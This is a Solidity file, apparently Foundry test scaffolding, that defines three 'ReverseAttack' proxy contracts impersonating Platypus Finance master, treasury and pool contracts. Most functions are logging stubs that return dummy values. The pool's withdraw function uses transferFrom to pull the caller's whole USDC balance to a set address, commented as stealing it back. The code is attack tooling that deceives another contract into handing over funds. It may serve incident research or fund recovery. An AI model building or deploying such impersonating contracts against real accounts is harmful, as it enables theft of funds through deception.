// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {Test, console} from "forge-std/Test.sol";



contract PlatypusMasterReverseAttack_Proxy {

    IERC20 public constant USDC = IERC20(0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E);

    constructor() payable {
        // exploiter = IExploiter(_exploiter);
    }

    // function run(address[] calldata assets, uint256[] calldata amounts, uint256[] calldata premiums, address initiator, bytes calldata params) external {
    //     console.log("INSIDE RUN");
    //     exploiter.executeOperation(assets, amounts, premiums, initiator, params);
    //     console.log("AFTER EXECUTE OPERATION - no revert???");


    // }

    function withdraw(address token, uint256 liquidity, uint256 miniumAmount, address to, uint256 deadline) external pure {
      // return true; //maybe just do nothing???
      console.log("WITHDRAW CALLED");
    }

    function deposit(uint256 _pid, uint256 _amount) external pure returns (uint256 reward, uint256[] memory additionalRewards){
      console.log("MASTER DEPOSIT CALLED");
      // console.log("PID: ", _pid);
      // console.log("Amount: ", _amount);
      
      return (0, new uint256[](0));
    }

    function emergencyWithdraw(uint256 _pid) external pure {
      console.log("EMERGENCY WITHDRAW CALLED");
      // console.log("PID: ", _pid);
    }

    fallback() external payable {
        console.log("fallback sig:");
        console.logBytes4(msg.sig);
        console.logBytes(msg.data);
    } 


}

contract PlatypusTreasuryReverseAttack_Proxy {

    struct PositionView {
    uint256 collateralAmount;
    uint256 collateralUSD;
    uint256 borrowLimitUSP;
    uint256 liquidateLimitUSP;
    uint256 debtAmountUSP;
    uint256 debtShare;
    uint256 healthFactor;
    bool liquidable;
}

    constructor() payable {

    }

    function borrow(ERC20 _token, uint256 _amount) external pure {
      console.log("TREASURY BORROW CALLED");
    }

    function positionView(address _user, ERC20 _token) external pure returns (PositionView memory) {
        console.log("POSITION VIEW CALLED");
        return PositionView({
            collateralAmount: 0,
            collateralUSD: 0,
            borrowLimitUSP: 0,
            liquidateLimitUSP: 0,
            debtAmountUSP: 0,
            debtShare: 0,
            healthFactor: 0,
            liquidable: false
        });
    }

    fallback() external payable {
        console.log("Treasury fallback sig:");
        console.logBytes4(msg.sig);
        console.logBytes(msg.data);
    }

    receive() external payable {
        console.log("receive called with value: ", msg.value);
    }

}

contract PlatypusPoolReverseAttack_Proxy {

    IERC20 public constant USDC = IERC20(0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E);
    address proposer;

    constructor() payable{
        // proposer = _proposer; //proxy pattern rendered this broken.. need an initializer function
    }

    function swap(uint256 _amount0Out, uint256 _amount1Out, address to, bytes calldata data) external view {
      console.log("SWAP CALLED");
      _amount0Out; _amount1Out; to; data;
    }

    
    function deposit(address _token, uint256 _amount, address to, uint256 _deadline) external returns (uint256 liquidity) {
      console.log("POOL DEPOSIT CALLED");
      _token; _amount; to; _deadline;
      // console.log("Token: ", _token);
      // console.log("Amount: ", _amount);
      // console.log("To: ", to);
      // console.log("Deadline: ", _deadline);
      // return 0;
    }
    function assetOf(address _token) external view returns (address) {
      _token;
      return address(0xAEf735B1E7EcfAf8209ea46610585817Dc0a2E16);
    }

    function withdraw(
        address _token,
        uint256 _liquidity,
        uint256 _minimumAmount,
        address _to,
        uint256 _deadline
    ) external returns (uint256 amount) {
      _token; _liquidity; _minimumAmount; _to; _deadline;
      console.log("POOL WITHDRAW CALLED");
      USDC.transferFrom(msg.sender, proposer, USDC.balanceOf(msg.sender)); // Steal back the USDC
      // console.log(proposer);
      return 0;
    }

    function swap(
        address fromToken,
        address toToken,
        uint256 fromAmount,
        uint256 minimumToAmount,
        address to,
        uint256 deadline
    ) external returns (uint256 actualToAmount, uint256 haircut) {
      console.log("POOL SWAP CALLED");
      return (0, 0); // Placeholder return values
    }

    function initialize(address _proposer) external {
      proposer = _proposer;
    }

    fallback() external payable {
      console.log("Fallback called with data: ");
      // console.logBytes(msg.sig);
      console.logBytes(msg.data);
    }
    // fallback() external payable { console.logBytes4(msg.sig); }

}